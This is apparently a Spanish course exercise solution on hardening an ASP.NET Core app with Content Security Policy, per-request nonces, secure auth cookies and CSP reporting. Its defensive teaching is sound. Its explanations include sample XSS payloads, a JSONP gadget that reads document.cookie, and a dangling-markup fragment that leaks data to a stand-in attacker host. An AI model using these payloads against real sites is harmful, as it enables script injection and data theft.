# Módulo 5 · Objetivo 8 — Ejercicio de Defensa .NET #2: Content Security Policy y cookies seguras

## Consigna
La codificación de salida es la defensa principal contra XSS, pero una buena **CSP** limita el daño cuando algo se escapa. Implementar **defensa en profundidad** en una app ASP.NET Core que sirve un frontend Angular/React: middleware de cabeceras de seguridad, nonce por petición, cookie de auth segura, prueba de la política (bloqueo + Report-Only + endpoint de reportes) y las respuestas conceptuales.

---

## 1 y 2. Middleware de cabeceras de seguridad + nonce por petición

### `SecurityHeadersMiddleware.cs`
```csharp
using System.Security.Cryptography;

public class SecurityHeadersMiddleware
{
    private readonly RequestDelegate _next;
    public SecurityHeadersMiddleware(RequestDelegate next) => _next = next;

    public async Task InvokeAsync(HttpContext context)
    {
        // (2) Nonce criptográficamente aleatorio por petición (128 bits)
        var nonce = Convert.ToBase64String(RandomNumberGenerator.GetBytes(16));

        // Guardarlo para que las vistas lo pongan en <script nonce="...">
        context.Items["CspNonce"] = nonce;

        var headers = context.Response.Headers;

        // (1) Content-Security-Policy (modo enforce)
        var csp =
            "default-src 'self'; " +
            $"script-src 'self' 'nonce-{nonce}'; " +   // sin 'unsafe-inline' ni 'unsafe-eval'
            "style-src 'self'; " +
            "img-src 'self' data:; " +
            "font-src 'self'; " +
            "connect-src 'self'; " +
            "object-src 'none'; " +
            "base-uri 'self'; " +
            "frame-ancestors 'none'; " +
            "form-action 'self'";

        headers["Content-Security-Policy"] = csp;
        headers["X-Content-Type-Options"] = "nosniff";
        headers["Referrer-Policy"] = "strict-origin-when-cross-origin";
        headers["X-Frame-Options"] = "DENY"; // refuerzo de frame-ancestors para navegadores viejos

        await _next(context);
    }
}

public static class SecurityHeadersMiddlewareExtensions
{
    public static IApplicationBuilder UseSecurityHeaders(this IApplicationBuilder app)
        => app.UseMiddleware<SecurityHeadersMiddleware>();
}
```

**Uso del nonce en la vista que sirve el shell (Razor):**
```razor
@{ var nonce = Context.Items["CspNonce"] as string; }

<script nonce="@nonce" src="~/bundle.js"></script>
<script nonce="@nonce">
    // estado inicial ya serializado y escapado (ver Objetivo 7)
    window.__INITIAL_STATE__ = @Html.Raw(Model.SafeInitialStateJson);
</script>
```

**¿Por qué el nonce debe ser distinto en cada respuesta?**
El nonce es un "permiso de un solo uso" para los scripts legítimos de **esa** respuesta. Si fuera **fijo o reutilizado**, el atacante lo leería del HTML (es público) y pondría `nonce="elvalor"` en su script inyectado, que entonces **sería autorizado**, anulando la CSP. Al ser **aleatorio e impredecible por respuesta**, el markup que inyecta el atacante —armado sin conocer el nonce actual— **no puede llevar un nonce válido**, y un nonce de una respuesta anterior ya no sirve. Por eso debe generarse con un **CSPRNG** (`RandomNumberGenerator`) y ser **único por petición**.

---

## 3. Cookie de autenticación segura

### `Program.cs`
```csharp
using Microsoft.AspNetCore.Authentication.Cookies;

var builder = WebApplication.CreateBuilder(args);

builder.Services.AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme)
    .AddCookie(options =>
    {
        options.Cookie.HttpOnly     = true;                       // JS no puede leer la cookie
        options.Cookie.SecurePolicy = CookieSecurePolicy.Always;  // solo por HTTPS
        options.Cookie.SameSite     = SameSiteMode.Strict;        // ver justificación
        options.Cookie.Name         = "__Host-auth";              // prefijo __Host- (Secure, Path=/, sin Domain)
        options.Cookie.Path         = "/";
    });

var app = builder.Build();

app.UseHttpsRedirection();

// (orden) El middleware de seguridad va TEMPRANO: así TODAS las respuestas
// (vistas, estáticos y páginas de error) llevan las cabeceras.
app.UseSecurityHeaders();

app.UseStaticFiles();
app.UseRouting();
app.UseAuthentication();
app.UseAuthorization();

app.MapControllers();
app.Run();
```

**Justificación de `SameSite`:** para la cookie de **autenticación** de un panel de gestión elijo **`Strict`**: la cookie **nunca** viaja en peticiones cross-site (ni siquiera en una navegación top-level desde un link externo), lo que da la **máxima protección contra CSRF**. El costo es de UX —si un usuario llega desde un link externo, la primera carga va sin sesión y debe reingresar—, aceptable en una app sensible. Si se necesitara que un link externo deje al usuario ya logueado, la opción pragmática sería **`Lax`** (manda la cookie en navegaciones GET top-level, pero no en POST/subrecursos cross-site). Sumo el prefijo **`__Host-`**, que obliga a `Secure`, `Path=/` y sin `Domain`, atando la cookie al host exacto.

---

## 4. Probar la política

### a) Script inline bloqueado (enforce)
Al intentar ejecutar un script inline inyectado (desde la consola, por un XSS, o metiendo `<script>alert(1)</script>` con Burp en una respuesta), el navegador lo **bloquea** y reporta en consola:

```
Refused to execute inline script because it violates the following Content Security Policy
directive: "script-src 'self' 'nonce-…'". Either the 'unsafe-inline' keyword, a hash
('sha256-…'), or a nonce ('nonce-…') is required to enable inline execution.
```

Un handler inline inyectado (`<img src=x onerror=alert(1)>`) produce:
```
Refused to execute inline event handler because it violates the following Content Security
Policy directive: "script-src 'self' 'nonce-…'".
```

Y un script externo de un dominio no permitido:
```
Refused to load the script 'https://evil.tld/x.js' because it violates the following
Content Security Policy directive: "script-src 'self' 'nonce-…'".
```

> *(Adjuntar aquí la captura de la pestaña Console de las DevTools / de Burp con el error.)*

### b) Modo Report-Only + endpoint de reportes
Para probar una política sin romper nada, se usa la cabecera **`Content-Security-Policy-Report-Only`** (no bloquea, solo **reporta** las violaciones) y se declara el grupo de endpoints con **`Report-To`**:

```csharp
// En el middleware, variante Report-Only (se puede enviar JUNTO con la enforce):
headers["Report-To"] =
    "{\"group\":\"csp-endpoint\",\"max_age\":10886400," +
    "\"endpoints\":[{\"url\":\"https://localhost:5001/api/csp-report\"}]}";

var cspReportOnly = csp + "; report-to csp-endpoint; report-uri /api/csp-report";
headers["Content-Security-Policy-Report-Only"] = cspReportOnly;
```
> Se puede enviar **enforce** (`Content-Security-Policy`) y **Report-Only** a la vez: una política estricta aplicada y otra aún más estricta "en observación". `report-uri` queda como fallback de navegadores que no soportan `report-to`.

**Endpoint que recibe los reportes:**
```csharp
[ApiController]
[Route("api/csp-report")]
public class CspReportController : ControllerBase
{
    private readonly ILogger<CspReportController> _logger;
    public CspReportController(ILogger<CspReportController> logger) => _logger = logger;

    [HttpPost]
    [AllowAnonymous]
    [Consumes("application/csp-report", "application/reports+json", "application/json")]
    public async Task<IActionResult> Receive()
    {
        using var reader = new StreamReader(Request.Body);
        var body = await reader.ReadToEndAsync();
        _logger.LogWarning("CSP violation: {Report}", body);  // o persistir/alertar
        return NoContent(); // 204
    }
}
```
El navegador envía un JSON con el `blocked-uri`, la `violated-directive`, el `document-uri`, etc. — útil para detectar intentos de XSS y afinar la política antes de pasarla a enforce.

> *(Adjuntar aquí la captura del reporte recibido en el log / en el endpoint.)*

---

## 5. ¿Qué ataques de XSS NO detiene una CSP? ¿Por qué no reemplaza al output encoding?

**Lo que una CSP NO detiene:**
- **Gadgets en dominios permitidos.** Si `script-src` incluye un dominio (o `'self'`) que aloja un **endpoint JSONP** o una **librería vulnerable/vieja** (p. ej. AngularJS), el atacante la usa como trampolín: `<script src="https://permitido.com/jsonp?callback=alert(document.cookie)">` ejecuta su código **desde un origen autorizado**. Un `'self'` con un **open redirect** o **upload que sirve JS** se abusa igual.
- **Robo de datos por inyección de HTML sin script (dangling markup / exfiltración).** Aunque el script esté bloqueado, inyectar `<img src='https://evil.tld/?leak=` o un `<form action>` o CSS puede **filtrar** tokens/datos del DOM. Y un **phishing dentro del dominio** (formulario de login falso) **no necesita JavaScript**: la CSP no lo frena.
- **DOM-XSS vía gadget en un script confiable** ya permitido por el nonce.
- **La inyección en sí.** La CSP **no impide** que el HTML malicioso se inserte; solo limita la **ejecución de script**. Defacement, clickjacking de contenido y robo de datos sin script siguen en pie.

**Por qué no reemplaza al output encoding:** la CSP es una **mitigación de segunda capa** que asume que *algo ya se escapó*; **reduce el impacto**, pero la **vulnerabilidad sigue existiendo**, es **evadible** (gadgets, dominios permitidos, vectores sin script) y no todos los navegadores/configuraciones la aplican igual. El **output encoding** actúa en el **sink**: evita que el dato se **interprete** como código en primer lugar → es la **defensa primaria**. CSP = defensa en profundidad, **no** sustituto.

---

## 6. Por qué `script-src 'self' 'unsafe-inline'` prácticamente no protege

`'unsafe-inline'` **vuelve a habilitar todos los scripts inline y los handlers inline** (`<script>…</script>`, `onerror=`, `onclick=`, `javascript:`), que son **justo el vector más común de XSS**. Con esa directiva, un `<img src=x onerror=alert(1)>` o un `<script>` inyectado **se ejecuta normalmente**: la CSP solo restringiría los scripts **externos**, dejando pasar toda la inyección **inline**, que es la mayoría. Peor aún: en **CSP Nivel 2**, cuando está presente `'unsafe-inline'`, el navegador **ignora el nonce y los hashes**, así que agregarlo **anula** la protección basada en nonce. Por eso una política útil debe ser **nonce-based sin `'unsafe-inline'`** (o `'strict-dynamic'` con nonce en CSP3). Una CSP con `'unsafe-inline'` da una **falsa sensación de seguridad**: casi no aporta frente a XSS.

---

## Resumen de cabeceras aplicadas
| Cabecera | Valor | Para qué |
|---|---|---|
| `Content-Security-Policy` | `default-src 'self'; script-src 'self' 'nonce-…'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; …` | Limitar de dónde se carga/ejecuta todo; bloquear inline sin nonce. |
| `X-Content-Type-Options` | `nosniff` | Evitar MIME sniffing (un .txt/.json servido como script). |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | No filtrar la URL completa a terceros. |
| `X-Frame-Options` | `DENY` | Anti-clickjacking (refuerzo de `frame-ancestors`). |
| Cookie auth | `HttpOnly; Secure; SameSite=Strict; __Host-` | Reducir robo de cookie y CSRF. |

## Referencias
- MDN — CSP: https://developer.mozilla.org/es/docs/Web/HTTP/CSP
- OWASP — CSP Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html
- CSP Evaluator (Google): https://csp-evaluator.withgoogle.com/
- Microsoft Learn — Cookie authentication: https://learn.microsoft.com/es-es/aspnet/core/security/authentication/cookie
